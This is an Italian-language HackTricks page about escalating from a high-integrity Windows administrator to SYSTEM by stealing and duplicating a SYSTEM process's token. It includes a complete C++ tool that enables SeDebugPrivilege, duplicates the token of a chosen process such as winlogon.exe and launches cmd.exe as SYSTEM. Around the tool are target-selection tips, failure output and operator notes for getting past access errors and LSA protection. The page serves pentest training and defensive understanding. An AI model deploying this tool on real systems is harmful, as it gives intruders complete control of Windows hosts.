# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate da High a System

{{#include ../../banners/hacktricks-training.md}}

Questa pagina riguarda la versione **manuale** del passaggio da un **processo amministratore con integrità elevata** a **`NT AUTHORITY\SYSTEM`** tramite **l'apertura di un processo SYSTEM non protetto, la duplicazione del relativo token e l'avvio di un processo figlio con quel token**.

Se disponi solo di **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** ma **non riesci ad aprire un processo SYSTEM adatto**, in genere è più affidabile usare il metodo **Potato / named pipe** :

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Se il tuo obiettivo non è solo ottenere `SYSTEM`, ma un **token SYSTEM con il maggior numero possibile di privilegi**, consulta anche:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Triage rapida

Prima di provare a rubare un token, verifica rapidamente il contesto:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Note pratiche:

- Un token amministrativo con **integrità elevata** di solito basta per **abilitare `SeDebugPrivilege`** e aprire molti processi SYSTEM non protetti.
- **`CreateProcessWithTokenW` richiede `SeImpersonatePrivilege`** per il chiamante. Se l'API restituisce l'errore `1314`, dopo aver duplicato un token primario SYSTEM prova a usare `CreateProcessAsUserW`.
- Nelle versioni moderne di Windows, **`lsass.exe` è spesso un obiettivo poco adatto** , perché **la protezione LSA / PPL** blocca l'accesso anche agli amministratori con `SeDebugPrivilege`. Preferisci **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** o un processo **`svchost.exe`** avviato precocemente come SYSTEM.
- Non tutti i processi SYSTEM hanno un token altrettanto utile. Se ottieni SYSTEM ma noti che mancano dei privilegi, prova un altro processo SYSTEM invece di supporre che la tecnica non funzioni.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Scegli attentamente il PID

Il modo più semplice per far funzionare la procedura in modo affidabile è **scegliere un processo SYSTEM la cui DACL consenta effettivamente agli amministratori di esaminare il processo e duplicarne il token**.

Buoni candidati da provare per primi:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- alcune istanze di `svchost.exe` avviate precocemente come SYSTEM

Da evitare in genere:

- `lsass.exe` negli host in cui è abilitata la **protezione RunAsPPL / LSA**
- processi protetti o sensibili per la sicurezza che restituiscono `Access denied` anche dopo aver abilitato `SeDebugPrivilege`

Puoi esaminare i processi candidati e i relativi token/ACL con **Process Explorer** o **Process Hacker** , eseguiti con privilegi elevati.

### <span class="translation-source-anchor" id="code"></span>Codice

Il codice seguente proviene da [questo articolo sui token di accesso](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Accetta un **ID di processo come argomento** e avvia una shell dei comandi **con l'identità dell'utente** di quel processo.<sup>[[3]](#references)</sup>\
Da un processo con integrità elevata puoi **specificare il PID di un processo in esecuzione come System** (ad esempio `winlogon`, `wininit`) ed eseguire `cmd.exe` come SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Note utili su API e diritti di accesso

L'esempio usa `MAXIMUM_ALLOWED`, ma per le operazioni reali è utile ricordare i requisiti minimi:

- `OpenProcessToken()` richiede solo che l'**handle del processo** sia stato aperto con **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Per usare `CreateProcessWithTokenW()`, l'**handle del token primario** deve avere i diritti **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` deve creare un **token primario** (`TokenPrimary`), non soltanto un token di rappresentazione.
- Se hai già assunto l'identità di SYSTEM e `CreateProcessWithTokenW()` continua a fallire con `1314`, prova invece `CreateProcessAsUserW()`.

Ciò significa che **aprire il processo di destinazione con `PROCESS_ALL_ACCESS` di solito non è necessario ed è più invasivo** che richiedere semplicemente i diritti necessari per interrogare il token.

## <span class="translation-source-anchor" id="error"></span>Errore

A volte potresti provare ad assumere l'identità di System senza riuscirci, ottenendo un risultato simile al seguente:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Ciò significa che, anche se stai eseguendo il processo con un livello di integrità elevato, **non disponi di autorizzazioni sufficienti** sul processo o sul token di destinazione.\
Controlliamo le autorizzazioni dell'amministratore corrente sui processi `svchost.exe` con **Process Explorer** (oppure puoi usare anche **Process Hacker**):

1. Seleziona un processo `svchost.exe`
2. Fai clic con il pulsante destro del mouse --> Proprietà
3. Nella scheda «Sicurezza», fai clic sul pulsante «Autorizzazioni» in basso a destra
4. Fai clic su «Avanzate»
5. Seleziona «Amministratori» e fai clic su «Modifica»
6. Fai clic su «Mostra autorizzazioni avanzate»

![Codice - Errore: 6. Fai clic su «Mostra autorizzazioni avanzate»](<../../images/image (437).png>)

L'immagine precedente mostra tutti i privilegi di cui dispone «Amministratori» sul processo selezionato (come puoi vedere, nel caso di `svchost.exe` dispone solo del privilegio «Query»)

Ecco i privilegi di cui dispone «Amministratori» su `winlogon.exe`:

![Codice - Errore: ecco i privilegi di cui dispone «Amministratori» su winlogon.exe](<../../images/image (1102).png>)

All'interno di quel processo, «Amministratori» può «Leggere la memoria» e «Leggere le autorizzazioni», il che probabilmente consente agli amministratori di assumere l'identità del token usato dal processo.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Cause comuni degli errori

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: la DACL del processo ti impedisce l'accesso oppure il processo di destinazione è **protetto/PPL**. Scegli un altro processo SYSTEM.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: l'handle del token è stato aperto senza diritti sufficienti oppure la DACL del token di destinazione impedisce la duplicazione.
- **`CreateProcessWithTokenW()` -> `1314`**: il chiamante non ha attualmente abilitato **`SeImpersonatePrivilege`** . Prova prima ad abilitarlo oppure usa `CreateProcessAsUserW()` con il token primario duplicato.
- **`CreateProcessWithTokenW()` -> `1326`** dopo i precedenti errori: spesso significa semplicemente che il precedente passaggio di duplicazione del token o di impersonificazione non è riuscito, quindi non è disponibile alcun token primario utilizzabile per avviare il processo figlio.

## <span class="translation-source-anchor" id="operator-notes"></span>Note operative

- Questa tecnica è ottima quando si dispone già di **privilegi di amministratore locale e integrità elevata** e si vuole solo un metodo rapido e manuale per ottenere i privilegi SYSTEM senza avviare un servizio o una catena di coercizione tramite named pipe.
- Negli ambienti Windows 11 / Server con protezioni rafforzate, **la protezione LSA è sempre più diffusa**, quindi un flusso di lavoro che presume che `lsass.exe` sia sempre leggibile è fragile. **`winlogon.exe` / `wininit.exe` / `services.exe` sono di solito scelte iniziali migliori**.<sup>[[2]](#references)</sup>
- Se ti trovi nel contesto di un **account di servizio** anziché su un desktop di amministratore con privilegi elevati, la **famiglia Potato** è di solito più adatta di quanto descritto in questa pagina.



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: abuso dei token di Windows per compromettere Active Directory senza accedere a LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Comprendere e abusare dei token di processo — Parte II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
